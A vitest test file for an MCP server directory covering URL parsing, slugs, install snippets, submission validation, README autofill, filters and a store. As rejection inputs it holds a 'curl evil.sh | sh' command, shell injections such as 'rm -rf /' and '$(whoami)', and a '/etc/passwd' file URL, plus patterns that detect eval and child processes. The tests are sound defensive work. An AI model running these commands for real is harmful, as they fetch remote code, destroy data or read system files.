// v2.1.0 — the MCP directory's pure modules: GitHub URLs, slugs, install
// snippets, the submission schema, the README autofill, the listing filters,
// the in-memory store, and the seed data. No network, no Firebase.

import { readFileSync, readdirSync } from "node:fs";
import { join } from "node:path";
import { describe, expect, it } from "vitest";

import { autofill, codeBlocks, detectLicense, guessCategory, looseJson, readmeInstall, readmeSummary, readmeTitle, readmeTools, shellWords } from "@/lib/mcps/autofill";
import { fetchRawFile, fetchRepoFiles, REPO_FETCH_LIMITS } from "@/lib/mcps/fetchRepo";
import { EMPTY_QUERY, filterCards, fold, isFiltered, paginate, queryFromParams, queryToSearch, sortCards } from "@/lib/mcps/filter";
import { GithubUrlParseError, normalizeGithubRepoUrl, parseGithubRepoUrl, rawFileUrl, repoKey } from "@/lib/mcps/github";
import { installSnippets, placeholder, serverKey, shellArg } from "@/lib/mcps/install";
import { cleanText, SubmissionSchema } from "@/lib/mcps/schema";
import { PROMPTEA_MCP_ON_NPM, SEED_MCPS, SEED_SLUGS } from "@/lib/mcps/seed";
import { isReservedSlug, ROUTE_SLUGS, SLUG_RE, slugify, submissionSlug } from "@/lib/mcps/slug";
import { createMemoryMcpStore, SUBMISSION_CLIENT_DAILY_CAP, SUBMISSION_DAILY_CAP, type NewSubmission } from "@/lib/mcps/store";
import { clientFits, clientsFor, compatLevel, describe as describeEntry, MCP_CLIENTS, toCard, type McpCard } from "@/lib/mcps/types";
import { LANGS } from "@/lib/domain";

const ROOT = join(__dirname, "..", "..");

const code = (e: unknown) => {
  try {
    (e as () => void)();
  } catch (err) {
    return err instanceof GithubUrlParseError ? err.code : "other";
  }
  return "ok";
};

describe("GitHub repository URLs", () => {
  it("accepts the usual spellings and rebuilds a canonical URL", () => {
    expect(parseGithubRepoUrl("https://github.com/microsoft/playwright-mcp")).toEqual({ owner: "microsoft", repo: "playwright-mcp" });
    expect(parseGithubRepoUrl("github.com/microsoft/playwright-mcp.git")).toEqual({ owner: "microsoft", repo: "playwright-mcp" });
    expect(parseGithubRepoUrl("http://www.github.com/a/b?tab=readme#top")).toEqual({ owner: "a", repo: "b" });
    expect(normalizeGithubRepoUrl("github.com/modelcontextprotocol/servers/tree/main/src/fetch/")).toBe("https://github.com/modelcontextprotocol/servers/tree/main/src/fetch");
  });

  it("refuses other hosts, credentials, ports, files, issues and reserved paths", () => {
    expect(code(() => parseGithubRepoUrl("https://gitlab.com/a/b"))).toBe("not_github");
    expect(code(() => parseGithubRepoUrl("https://github.com.evil.example/a/b"))).toBe("not_github");
    expect(code(() => parseGithubRepoUrl("https://user:pw@github.com/a/b"))).toBe("not_github");
    expect(code(() => parseGithubRepoUrl("https://github.com:8443/a/b"))).toBe("not_github");
    expect(code(() => parseGithubRepoUrl("javascript:alert(1)"))).not.toBe("ok");
    expect(code(() => parseGithubRepoUrl("file:///etc/passwd"))).toBe("not_github");
    expect(code(() => parseGithubRepoUrl("https://github.com/a"))).toBe("not_repo");
    expect(code(() => parseGithubRepoUrl("https://github.com/a/b/blob/main/README.md"))).toBe("not_repo");
    expect(code(() => parseGithubRepoUrl("https://github.com/a/b/issues/1"))).toBe("not_repo");
    expect(code(() => parseGithubRepoUrl("https://github.com/settings/profile"))).toBe("not_repo");
    expect(code(() => parseGithubRepoUrl("https://github.com/a/b/tree/main/../../x"))).toBe("not_repo");
    // Dot segments are resolved by the URL parser before parsing: they can never leave the repository.
    expect(parseGithubRepoUrl("https://github.com/a/b/tree/main/%2e%2e/x")).toMatchObject({ owner: "a", repo: "b" });
    expect(code(() => parseGithubRepoUrl(""))).toBe("invalid_url");
    expect(code(() => parseGithubRepoUrl(`https://github.com/a/${"b".repeat(400)}`))).toBe("invalid_url");
    expect(code(() => parseGithubRepoUrl("https://github.com/a/b c"))).toBe("invalid_url");
  });

  it("keys a server case-insensitively by owner and repo, and builds raw URLs on GitHub's raw host only", () => {
    expect(repoKey(parseGithubRepoUrl("https://github.com/Microsoft/Playwright-MCP"))).toBe("microsoft/playwright-mcp");
    expect(repoKey(parseGithubRepoUrl("https://github.com/a/b/tree/dev/src/x"))).toBe("a/b/src/x");
    expect(rawFileUrl({ owner: "a", repo: "b" }, "README.md")).toBe("https://raw.githubusercontent.com/a/b/HEAD/README.md");
    expect(rawFileUrl({ owner: "a", repo: "b", ref: "main", path: "src/x" }, "package.json")).toBe("https://raw.githubusercontent.com/a/b/main/src/x/package.json");
  });
});

describe("slugs", () => {
  it("slugifies names and drops npm scopes", () => {
    expect(slugify("Chrome DevTools MCP")).toBe("chrome-devtools-mcp");
    expect(slugify("@acme/Weather_Server")).toBe("weather-server");
    expect(slugify("Árbol ñandú")).toBe("arbol-nandu");
    expect(slugify("!!!")).toBe("");
    expect(slugify("x".repeat(80))).toHaveLength(48);
  });

  it("never lets a submission take a seed's slug or a route", () => {
    for (const s of SEED_SLUGS) expect(isReservedSlug(s)).toBe(true);
    for (const s of ROUTE_SLUGS) expect(isReservedSlug(s)).toBe(true);
    expect(submissionSlug("GitHub", "someone", "gh-mcp")).toBe("someone-github");
    expect(submissionSlug("Submit", "acme", "submit")).toBe("acme-submit");
    expect(submissionSlug("Weather", "acme", "weather-mcp")).toBe("weather");
    expect(submissionSlug("!!!", "acme", "Weather.MCP")).toBe("weather-mcp");
    expect(SLUG_RE.test(submissionSlug("", "", ""))).toBe(true);
  });
});

describe("install snippets", () => {
  const stdio = { slug: "weather", clients: [...MCP_CLIENTS], install: { transport: "stdio" as const, command: "npx", args: ["-y", "@acme/weather", "/path with space"], env: ["WEATHER_API_KEY"] } };
  const http = { slug: "docs", clients: [...MCP_CLIENTS], install: { transport: "http" as const, url: "https://mcp.example.com/mcp", header: "Authorization" } };

  it("writes one snippet per client, each in its client's format", () => {
    const s = installSnippets(stdio);
    // ChatGPT only connects to remote servers: a local one gets no ChatGPT snippet.
    expect(s.map((x) => x.client)).toEqual(MCP_CLIENTS.filter((c) => c !== "chatgpt"));
    expect(installSnippets(http).map((x) => x.client)).toEqual([...MCP_CLIENTS]);
    const by = Object.fromEntries(s.map((x) => [x.client, x]));
    expect(by["claude-code"].code).toBe("claude mcp add weather -e WEATHER_API_KEY=YOUR_WEATHER_API_KEY -- npx -y @acme/weather '/path with space'");
    expect(JSON.parse(by["claude-desktop"].code)).toEqual({ mcpServers: { weather: { command: "npx", args: ["-y", "@acme/weather", "/path with space"], env: { WEATHER_API_KEY: "YOUR_WEATHER_API_KEY" } } } });
    expect(JSON.parse(by.cursor.code).mcpServers.weather.command).toBe("npx");
    expect(JSON.parse(by.vscode.code).servers.weather.type).toBe("stdio");
    expect(by.vscode.file).toBe(".vscode/mcp.json");
    expect(by.codex.format).toBe("toml");
    expect(by.codex.code).toContain("[mcp_servers.weather]");
    expect(by.codex.code).toContain('env = { "WEATHER_API_KEY" = "YOUR_WEATHER_API_KEY" }');
    expect(by["gemini-cli"].file).toBe("~/.gemini/settings.json");
    expect(JSON.parse(by["gemini-cli"].code).mcpServers.weather).toEqual({ command: "npx", args: ["-y", "@acme/weather", "/path with space"], env: { WEATHER_API_KEY: "YOUR_WEATHER_API_KEY" } });
  });

  it("writes remote servers as URLs, and Claude Desktop as connector steps", () => {
    const by = Object.fromEntries(installSnippets(http).map((x) => [x.client, x]));
    expect(by["claude-code"].code).toBe("claude mcp add --transport http docs https://mcp.example.com/mcp --header 'Authorization: Bearer YOUR_API_KEY'");
    expect(by["claude-desktop"]).toMatchObject({ format: "steps", code: "https://mcp.example.com/mcp" });
    expect(JSON.parse(by.windsurf.code).mcpServers.docs.serverUrl).toBe("https://mcp.example.com/mcp");
    expect(JSON.parse(by.vscode.code).servers.docs).toEqual({ type: "http", url: "https://mcp.example.com/mcp", headers: { Authorization: "Bearer YOUR_API_KEY" } });
    expect(by.codex.code).toContain('url = "https://mcp.example.com/mcp"');
    // Gemini CLI: httpUrl is streamable HTTP (url would mean SSE).
    expect(JSON.parse(by["gemini-cli"].code).mcpServers.docs).toEqual({ httpUrl: "https://mcp.example.com/mcp", headers: { Authorization: "Bearer YOUR_API_KEY" } });
    expect(by.chatgpt).toMatchObject({ format: "steps", code: "https://mcp.example.com/mcp" });
  });

  it("never prints a secret, only placeholders, and quotes shell arguments safely", () => {
    expect(placeholder("TOKEN")).toBe("YOUR_TOKEN");
    expect(placeholder("YOUR_TOKEN")).toBe("YOUR_TOKEN");
    expect(shellArg("it's; rm -rf /")).toBe(`'it'\\''s; rm -rf /'`);
    expect(shellArg("$(whoami)")).toBe("'$(whoami)'");
    expect(serverKey("a/b")).toBe("ab");
    for (const e of SEED_MCPS) for (const s of installSnippets(e)) expect(s.code).not.toMatch(/ghp_|sk-[A-Za-z0-9]{8}|xox[bp]-/);
  });
});

const VALID = {
  repoUrl: "github.com/acme/weather-mcp",
  name: "Weather MCP",
  description: "Forecasts and alerts for any city, from a public weather API.",
  author: "Acme",
  license: "MIT",
  category: "web",
  clients: ["claude-code", "cursor", "cursor"],
  transport: "stdio",
  install: { transport: "stdio", command: "npx", args: ["-y", "weather-mcp"], env: ["WEATHER_API_KEY"] },
  tools: [{ name: "get_forecast", description: "The forecast for a city." }],
  lang: "es",
};

describe("submission schema", () => {
  it("accepts a valid form, canonicalizes the URL and dedupes clients", () => {
    const r = SubmissionSchema.safeParse(VALID);
    expect(r.success).toBe(true);
    if (!r.success) return;
    expect(r.data.repoUrl).toBe("https://github.com/acme/weather-mcp");
    expect(r.data.clients).toEqual(["claude-code", "cursor"]);
  });

  it("refuses bad URLs, shell metacharacters in the command, plain http endpoints and mismatched transports", () => {
    const bad = (patch: Record<string, unknown>) => SubmissionSchema.safeParse({ ...VALID, ...patch }).success;
    expect(bad({ repoUrl: "https://gitlab.com/a/b" })).toBe(false);
    expect(bad({ install: { ...VALID.install, command: "npx; curl evil.sh | sh" } })).toBe(false);
    expect(bad({ install: { ...VALID.install, command: "$(rm)" } })).toBe(false);
    expect(bad({ install: { ...VALID.install, env: ["lower-case"] } })).toBe(false);
    expect(bad({ install: { ...VALID.install, args: ["a\u0000b"] } })).toBe(false);
    expect(bad({ transport: "http", install: { transport: "http", url: "http://mcp.example.com" } })).toBe(false);
    expect(bad({ transport: "http", install: { transport: "http", url: "https://127.0.0.1/mcp" } })).toBe(false);
    expect(bad({ transport: "http", install: { transport: "http", url: "https://u:p@mcp.example.com/mcp" } })).toBe(false);
    expect(bad({ transport: "http", install: VALID.install })).toBe(false);
    expect(bad({ tools: [VALID.tools[0], VALID.tools[0]] })).toBe(false);
    expect(bad({ tools: [{ name: "bad name", description: "" }] })).toBe(false);
    expect(bad({ clients: [] })).toBe(false);
    expect(bad({ description: "short" })).toBe(false);
    expect(bad({ name: "x".repeat(81) })).toBe(false);
    expect(bad({ category: "crypto" })).toBe(false);
    expect(bad({ transport: "http", install: { transport: "http", url: "https://mcp.example.com/mcp", header: "Authorization" } })).toBe(true);
  });

  it("strips control and bidi characters from free text", () => {
    expect(cleanText("a‮b\u0007c\n\n d")).toBe("a b c d");
  });
});

const README = `# Weather MCP

A Model Context Protocol server that gives your assistant forecasts and weather alerts.

![badge](https://img.shields.io/badge/x)

## Install

\`\`\`json
{
  // Claude Desktop
  "mcpServers": {
    "weather": { "command": "npx", "args": ["-y", "weather-mcp"], "env": { "WEATHER_API_KEY": "<key>" }, },
  },
}
\`\`\`

## Tools

- **get_forecast** - The forecast for a city.
- \`get_alerts\`: Active alerts for a region.

| Tool | Description |
| --- | --- |
| \`list_cities\` | Cities with data. |

### Example

## License

MIT
`;

describe("README autofill (parsing only)", () => {
  it("reads the title, summary, install block and tools", () => {
    expect(readmeTitle(README)).toBe("Weather MCP");
    expect(readmeSummary(README)).toMatch(/^A Model Context Protocol server/);
    expect(codeBlocks(README)[0].lang).toBe("json");
    expect(looseJson('{"a": 1, /* c */ "b": [2,],}')).toEqual({ a: 1, b: [2] });
    expect(readmeInstall(README)).toEqual({ transport: "stdio", command: "npx", args: ["-y", "weather-mcp"], env: ["WEATHER_API_KEY"] });
    expect(readmeTools(README).map((t) => t.name)).toEqual(["get_forecast", "get_alerts", "list_cities"]);
  });

  it("v2.1.1: a # comment in a code block is not the title; an H2-first README uses its H2", () => {
    // microsoft/playwright-mcp: no H1, "## Playwright MCP" first, "# For VS Code" inside a bash block.
    const pw = "## Playwright MCP\n\nA server.\n\n```bash\n# For VS Code\ncode --add-mcp '{}'\n```\n\n### Tools\n";
    expect(readmeTitle(pw)).toBe("Playwright MCP");
    expect(readmeTitle("Intro text\n\n## Install\n\n```sh\n# Not a title\n```\n")).toBeUndefined();
    expect(readmeTitle("# Real Title\n\n## Other\n")).toBe("Real Title");
  });

  it("v2.1.1: nested list items under a tool are its parameters, not more tools", () => {
    // upstash/context7 and github/github-mcp-server list parameters as indented items.
    const md = [
      "## Available Tools",
      "",
      "- `resolve-library-id`: Resolves a library name into a Context7 ID.",
      "  - `query` (required): The user's question",
      "  - `libraryName` (required): Library name to search for",
      "- `query-docs`: Retrieves documentation for a library.",
      "  - `library_id` (required): Exact Context7 ID",
      "",
      "### Actions",
      "",
      "- **actions_get** - Get details of GitHub Actions resources",
      "  - `method`: The method to execute (string, required)",
      "  - `owner`: Repository owner (string, required)",
      "- **actions_list** - List GitHub Actions workflows",
      "  - `page`: Page number (number, optional)",
    ].join("\n");
    expect(readmeTools(md).map((t) => t.name)).toEqual(["resolve-library-id", "query-docs", "actions_get", "actions_list"]);
  });

  it("falls back to a claude mcp add line, and reads remote servers", () => {
    expect(readmeInstall("```bash\nclaude mcp add --transport http docs https://mcp.example.com/mcp --header \"Authorization: Bearer x\"\n```")).toEqual({
      transport: "http",
      url: "https://mcp.example.com/mcp",
      header: "Authorization",
    });
    expect(readmeInstall("```sh\nclaude mcp add pw -e TOKEN=abc -- npx @playwright/mcp@latest\n```")).toEqual({ transport: "stdio", command: "npx", args: ["@playwright/mcp@latest"], env: ["TOKEN"] });
    expect(shellWords(`a "b c" 'd e'`)).toEqual(["a", "b c", "d e"]);
  });

  it("never copies a value from an env block: only the variable's name", () => {
    const got = readmeInstall('```json\n{"mcpServers":{"x":{"command":"npx","args":["x"],"env":{"API_KEY":"sk-live-123"}}}}\n```');
    expect(JSON.stringify(got)).not.toContain("sk-live-123");
    expect(got).toMatchObject({ env: ["API_KEY"] });
  });

  it("detects licenses, guesses a category and prefers package.json", () => {
    expect(detectLicense("MIT License\n\nPermission is hereby granted, free of charge")).toBe("MIT");
    expect(detectLicense("Apache License\nVersion 2.0, January 2004")).toBe("Apache-2.0");
    expect(detectLicense("something else")).toBeUndefined();
    expect(guessCategory("Playwright browser automation")).toBe("browser");
    expect(guessCategory("Query your Postgres database")).toBe("data");
    const a = autofill({ readme: README, packageJson: JSON.stringify({ name: "@acme/weather-mcp", description: "Weather for agents.", author: { name: "Acme" }, license: "Apache-2.0", bin: { w: "x" } }), license: null }, "weather-mcp");
    expect(a).toMatchObject({ name: "Weather MCP", description: "Weather for agents.", author: "Acme", license: "Apache-2.0", transport: "stdio" });
    expect(a.found).toEqual({ readme: true, packageJson: true, license: false });
    const npx = autofill({ readme: null, packageJson: JSON.stringify({ name: "@acme/tool", bin: "cli.js" }), license: null }, "tool");
    expect(npx.install).toEqual({ transport: "stdio", command: "npx", args: ["-y", "@acme/tool"] });
    const priv = autofill({ readme: null, packageJson: JSON.stringify({ name: "x", bin: "cli.js", private: true }), license: null }, "x");
    expect(priv.install).toBeUndefined();
    expect(autofill({ readme: null, packageJson: "{not json", license: null }, "repo").name).toBe("repo");
  });
});

describe("reading a repository from the browser", () => {
  const ref = { owner: "acme", repo: "weather-mcp" };
  const ok = (body: string, url = "https://raw.githubusercontent.com/acme/weather-mcp/HEAD/README.md") => {
    const res = new Response(body, { status: 200 });
    Object.defineProperty(res, "url", { value: url });
    return res;
  };

  it("sends no credentials or referrer and caps the size", async () => {
    let init: RequestInit | undefined;
    const got = await fetchRawFile(ref, "README.md", 100, async (_u, i) => {
      init = i;
      return ok("# hi");
    });
    expect(got).toBe("# hi");
    expect(init).toMatchObject({ credentials: "omit", referrerPolicy: "no-referrer" });
    expect(await fetchRawFile(ref, "README.md", 4, async () => ok("0123456789"))).toBeNull();
  });

  it("drops a response served from another host, a 404 and a network error", async () => {
    expect(await fetchRawFile(ref, "README.md", 100, async () => ok("x", "https://evil.example/README.md"))).toBeNull();
    expect(await fetchRawFile(ref, "README.md", 100, async () => new Response("nope", { status: 404 }))).toBeNull();
    expect(
      await fetchRawFile(ref, "README.md", 100, async () => {
        throw new TypeError("offline");
      }),
    ).toBeNull();
  });

  it("falls back to readme.md and reports an unreachable repository", async () => {
    const asked: string[] = [];
    const files = await fetchRepoFiles(ref, async (u) => {
      asked.push(u);
      return u.endsWith("/readme.md") ? ok("# lower", u) : new Response("", { status: 404 });
    });
    expect(files).toMatchObject({ readme: "# lower", packageJson: null, license: null, reachable: true });
    expect(asked.every((u) => u.startsWith("https://raw.githubusercontent.com/acme/weather-mcp/HEAD/"))).toBe(true);
    expect((await fetchRepoFiles(ref, async () => new Response("", { status: 404 }))).reachable).toBe(false);
    expect(REPO_FETCH_LIMITS.readmeBytes).toBeLessThanOrEqual(1024 * 1024);
  });
});

const card = (over: Partial<McpCard>): McpCard => ({
  slug: "x",
  name: "X",
  description: "",
  author: "a",
  license: "MIT",
  transport: "stdio",
  category: "other",
  clients: ["claude-code"],
  verified: false,
  source: "submission",
  toolCount: 0,
  toolNames: [],
  ...over,
});

describe("listing filters", () => {
  const cards = [
    card({ slug: "pw", name: "Playwright", category: "browser", toolNames: ["browser_click"], verified: true }),
    card({ slug: "c7", name: "Context7", transport: "http", category: "docs", clients: ["cursor"] }),
    card({ slug: "mem", name: "Memoria", description: "Grafo de conocimiento", category: "memory", author: "Ana Pérez" }),
  ];

  it("searches name, description, author and tool names, accent-insensitive", () => {
    expect(fold("Pérez")).toBe("perez");
    expect(filterCards(cards, { ...EMPTY_QUERY, q: "perez" }).map((c) => c.slug)).toEqual(["mem"]);
    expect(filterCards(cards, { ...EMPTY_QUERY, q: "click" }).map((c) => c.slug)).toEqual(["pw"]);
    expect(filterCards(cards, { ...EMPTY_QUERY, q: "grafo conocimiento" }).map((c) => c.slug)).toEqual(["mem"]);
    expect(filterCards(cards, { ...EMPTY_QUERY, q: "grafo playwright" })).toEqual([]);
  });

  it("filters by category, transport and client, and sorts verified first", () => {
    expect(filterCards(cards, { ...EMPTY_QUERY, transport: "http" }).map((c) => c.slug)).toEqual(["c7"]);
    expect(filterCards(cards, { ...EMPTY_QUERY, client: "cursor" }).map((c) => c.slug)).toEqual(["c7"]);
    expect(filterCards(cards, { ...EMPTY_QUERY, category: "browser" }).map((c) => c.slug)).toEqual(["pw"]);
    expect(sortCards(cards).map((c) => c.slug)).toEqual(["pw", "c7", "mem"]);
  });

  it("pages, and round-trips the query through the URL, dropping unknown values", () => {
    const many = Array.from({ length: 30 }, (_, i) => card({ slug: `s${i}` }));
    expect(paginate(many, 3)).toMatchObject({ page: 3, pages: 3, total: 30 });
    expect(paginate(many, 3).items).toHaveLength(6);
    expect(paginate(many, 99).page).toBe(3);
    expect(paginate([], 1)).toMatchObject({ page: 1, pages: 1, items: [] });
    const q = queryFromParams(new URLSearchParams("q=git&category=browser&transport=ftp&client=cursor&page=2"));
    expect(q).toEqual({ q: "git", category: "browser", transport: null, client: "cursor", source: null, page: 2 });
    expect(queryToSearch(q)).toBe("?q=git&category=browser&client=cursor&page=2");
    expect(queryToSearch(EMPTY_QUERY)).toBe("");
    expect(isFiltered(EMPTY_QUERY)).toBe(false);
    expect(queryFromParams({ page: "-4" }).page).toBe(1);
  });
});

const submission = (n: number, over: Partial<NewSubmission> = {}): NewSubmission => {
  const parsed = SubmissionSchema.parse({ ...VALID, repoUrl: `https://github.com/acme/server-${n}` });
  const { website: _w, ...form } = parsed;
  void _w;
  return { ...form, author: "acme", slug: `server-${n}`, repoKey: `acme/server-${n}`, submitterHash: "h1", ...over };
};

describe("the in-memory store applies the same rules as Firestore", () => {
  const now = new Date("2026-12-14T12:00:00Z");

  it("lists a submission at once, never as verified, and gives a taken slug a free variant", async () => {
    const store = createMemoryMcpStore();
    expect(await store.isSettled("acme/server-1")).toBe(false);
    expect(await store.submit(submission(1), now)).toMatchObject({ ok: true, slug: "server-1" });
    expect(await store.isSettled("acme/server-1")).toBe(true);
    expect((await store.listApprovedCards()).map((c) => c.slug)).toEqual(["server-1"]);
    expect(await store.getApproved("server-1")).toMatchObject({ source: "submission", verified: false, checkedAt: "2026-12-14" });
    expect(await store.submit(submission(2, { slug: "server-1" }), now)).toMatchObject({ ok: true, slug: "acme-server-1" });
    const third = await store.submit(submission(3, { slug: "server-1" }), now);
    expect(third).toMatchObject({ ok: true, slug: expect.stringMatching(/^server-1-[a-z0-9]+$/) });
  });

  it("a repeated check takes an entry off, brings it back, and never undoes a person's decision", async () => {
    const store = createMemoryMcpStore();
    await store.submit(submission(1), now);
    const [row] = await store.listForRecheck();
    await store.recordCheck(row, ["malware"], now);
    expect(await store.listApprovedCards()).toEqual([]);
    const [held] = await store.listForRecheck();
    expect(held.status).toBe("pending");
    await store.recordCheck(held, [], now);
    expect(await store.listApprovedCards()).toHaveLength(1);
    await store.review(row.id, { action: "reject" }, now);
    await store.recordCheck(row, [], now);
    expect(await store.listApprovedCards()).toEqual([]);
    expect(await store.listForRecheck()).toEqual([]);
    expect(await store.submit(submission(1), now)).toEqual({ ok: false, reason: "duplicate" });
  });

  it("refuses a second submission of the same server, and caps per client and per day", async () => {
    const store = createMemoryMcpStore();
    expect(await store.submit(submission(1), now)).toMatchObject({ ok: true });
    expect(await store.submit(submission(1, { slug: "other" }), now)).toEqual({ ok: false, reason: "duplicate" });
    for (let i = 2; i <= SUBMISSION_CLIENT_DAILY_CAP; i++) expect(await store.submit(submission(i), now)).toMatchObject({ ok: true });
    expect(await store.submit(submission(99), now)).toEqual({ ok: false, reason: "client_cap" });
    expect(await store.submit(submission(99), new Date("2026-12-15T00:00:01Z"))).toMatchObject({ ok: true });

    const busy = createMemoryMcpStore();
    for (let i = 0; i < SUBMISSION_DAILY_CAP; i++) expect(await busy.submit(submission(i, { submitterHash: `c${i}` }), now)).toMatchObject({ ok: true });
    expect(await busy.submit(submission(500, { submitterHash: "new" }), now)).toEqual({ ok: false, reason: "daily_cap" });
  });

  it("takes an entry down, refuses a taken slug and reports a missing id", async () => {
    const store = createMemoryMcpStore();
    const a = await store.submit(submission(1), now);
    const b = await store.submit(submission(2, { submitterHash: "h2" }), now);
    if (!a.ok || !b.ok) throw new Error("not stored");
    expect(await store.review(b.id, { action: "approve", slug: a.slug }, now)).toEqual({ ok: false, reason: "slug_taken" });
    expect(await store.review(b.id, { action: "reject", note: "spam" }, now)).toMatchObject({ ok: true, status: "rejected" });
    expect(await store.review("nope", { action: "reject" }, now)).toEqual({ ok: false, reason: "not_found" });
    expect((await store.listApprovedCards()).map((c) => c.slug)).toEqual(["server-1"]);
  });
});

describe("seed entries", () => {
  it("are approved, verified, valid and in every language", () => {
    expect(SEED_MCPS.length).toBeGreaterThanOrEqual(6);
    expect(new Set(SEED_MCPS.map((e) => e.slug)).size).toBe(SEED_MCPS.length);
    for (const e of SEED_MCPS) {
      expect(e, e.slug).toMatchObject({ status: "approved", verified: true, source: "seed" });
      expect(SLUG_RE.test(e.slug), e.slug).toBe(true);
      expect(normalizeGithubRepoUrl(e.repoUrl), e.slug).toBe(e.repoUrl);
      expect(e.install.transport, e.slug).toBe(e.transport);
      expect(e.checkedAt, e.slug).toMatch(/^\d{4}-\d{2}-\d{2}$/);
      expect((e.toolCount ?? e.tools.length) >= e.tools.length, e.slug).toBe(true);
      for (const l of LANGS) expect(describeEntry(e, l).length, `${e.slug} ${l}`).toBeGreaterThan(20);
      expect(toCard(e, "en").toolNames.length).toBeLessThanOrEqual(12);
      if (e.install.transport === "stdio") expect(e.install.env ?? [], e.slug).not.toContainEqual(expect.stringMatching(/[a-z]/));
    }
  });

  it("list Promptea's own tools exactly as the package registers them", () => {
    const src = readFileSync(join(ROOT, "packages", "promptea-mcp", "src", "server.ts"), "utf8");
    const block = src.match(/export const TOOL_NAMES = \[([\s\S]*?)\]/);
    expect(block).not.toBeNull();
    const names = [...block![1].matchAll(/"([a-z_]+)"/g)].map((m) => m[1]);
    const promptea = SEED_MCPS.find((e) => e.slug === "promptea")!;
    expect(promptea.tools.map((t) => t.name).sort()).toEqual(names.sort());
    // Published on 2026-12-15 (0.1.0): the page no longer shows the "not on npm" notice.
    expect(PROMPTEA_MCP_ON_NPM).toBe(true);
  });
});

describe("nothing in the directory runs submitted code", () => {
  it("has no eval, Function constructor, child processes or dynamic imports", () => {
    const dirs = [join(ROOT, "lib", "mcps"), join(ROOT, "components", "mcps"), join(ROOT, "app", "api", "mcps"), join(ROOT, "app", "api", "internal", "mcps")];
    const files: string[] = [];
    const walk = (d: string) => {
      for (const e of readdirSync(d, { withFileTypes: true })) {
        const p = join(d, e.name);
        if (e.isDirectory()) walk(p);
        else if (/\.tsx?$/.test(e.name)) files.push(p);
      }
    };
    dirs.forEach(walk);
    expect(files.length).toBeGreaterThan(10);
    for (const f of files) {
      // Code only: comment lines may name what is forbidden.
      const s = readFileSync(f, "utf8")
        .replace(/\/\*[\s\S]*?\*\//g, "")
        .split(/\r?\n/)
        .filter((l) => !/^\s*\/\//.test(l))
        .join("\n");
      expect(s, f).not.toMatch(/\beval\s*\(|new\s+Function\s*\(|child_process|node:vm|\bexecSync\b|\bspawn\s*\(|import\s*\(\s*[^"'`]/);
      expect(s, f).not.toMatch(/dangerouslySetInnerHTML/);
    }
  });

  it("only the browser reads repositories: no server module fetches a submitted URL", () => {
    for (const f of ["server.ts", "cached.ts", "store.ts", "schema.ts"]) {
      expect(readFileSync(join(ROOT, "lib", "mcps", f), "utf8"), f).not.toMatch(/\bfetch\s*\(/);
    }
    expect(readFileSync(join(ROOT, "app", "api", "mcps", "submit", "route.ts"), "utf8")).not.toMatch(/\bfetch\s*\(|fetchRepo/);
  });
});

describe("clients and compatibility (v2.1.1)", () => {
  it("offers ChatGPT only for remote servers", () => {
    expect(clientsFor("stdio")).not.toContain("chatgpt");
    expect(clientsFor("http")).toEqual([...MCP_CLIENTS]);
    expect(clientFits("chatgpt", "stdio")).toBe(false);
    expect(clientFits("gemini-cli", "stdio")).toBe(true);
  });

  it("no seed lists a client its transport cannot use, and compat only names listed clients", () => {
    for (const e of SEED_MCPS) {
      for (const c of e.clients) expect(clientFits(c, e.transport), `${e.slug} ${c}`).toBe(true);
      for (const c of Object.keys(e.compat ?? {})) expect(e.clients, `${e.slug} compat ${c}`).toContain(c);
    }
  });

  it("no seed claims a test Promptea has not recorded", () => {
    // "tested" needs a dated row ("| slug | client | date |") in the release record, and the other way round.
    const record = readFileSync(join(process.cwd(), "docs/release/v2.1.3/mcp-tests.md"), "utf8");
    const rows = [...record.matchAll(/^\| ([a-z0-9-]+) \| ([a-z-]+) \| \d{4}-\d{2}-\d{2} \|/gm)].map((m) => `${m[1]}:${m[2]}`);
    const claimed = SEED_MCPS.flatMap((e) => Object.entries(e.compat ?? {}).filter(([, v]) => v === "tested").map(([c]) => `${e.slug}:${c}`));
    expect([...claimed].sort()).toEqual([...rows].sort());
  });

  it("gives a level per client: config by default, more when the entry says so", () => {
    const e = { clients: clientsFor("stdio"), compat: { cursor: "documented" as const } };
    expect(compatLevel(e, "cursor")).toBe("documented");
    expect(compatLevel(e, "codex")).toBe("config");
    expect(compatLevel(e, "chatgpt")).toBeNull();
  });

  it("with a client chosen, better-supported servers come first", () => {
    const cards = SEED_MCPS.map((e) => toCard(e, "en"));
    const out = filterCards(cards, { ...EMPTY_QUERY, client: "codex" });
    const levels = out.map((c) => compatLevel(c, "codex"));
    expect(levels.indexOf("config")).toBeGreaterThan(levels.lastIndexOf("documented"));
    expect(filterCards(cards, { ...EMPTY_QUERY, client: "chatgpt" }).every((c) => c.transport === "http")).toBe(true);
  });

  it("drops ChatGPT from a local server's submission instead of rejecting it", () => {
    const base = {
      repoUrl: "https://github.com/acme/weather-mcp",
      name: "Weather",
      description: "Weather for any city, from a public API.",
      author: "Acme",
      license: "MIT",
      category: "data",
      clients: ["claude-code", "chatgpt"],
      transport: "stdio",
      install: { transport: "stdio", command: "npx", args: ["-y", "@acme/weather"] },
      tools: [],
      lang: "en",
    };
    const ok = SubmissionSchema.safeParse(base);
    expect(ok.success && ok.data.clients).toEqual(["claude-code"]);
    expect(SubmissionSchema.safeParse({ ...base, clients: ["chatgpt"] }).success).toBe(false);
  });

  it("the directory has twenty hand-checked servers, each with its check date", () => {
    expect(SEED_MCPS).toHaveLength(20);
    expect(new Set(SEED_MCPS.map((e) => e.slug)).size).toBe(20);
    for (const e of SEED_MCPS) expect(e.checkedAt, e.slug).toMatch(/^2026-12-(1[45]|22)$/);
  });
});
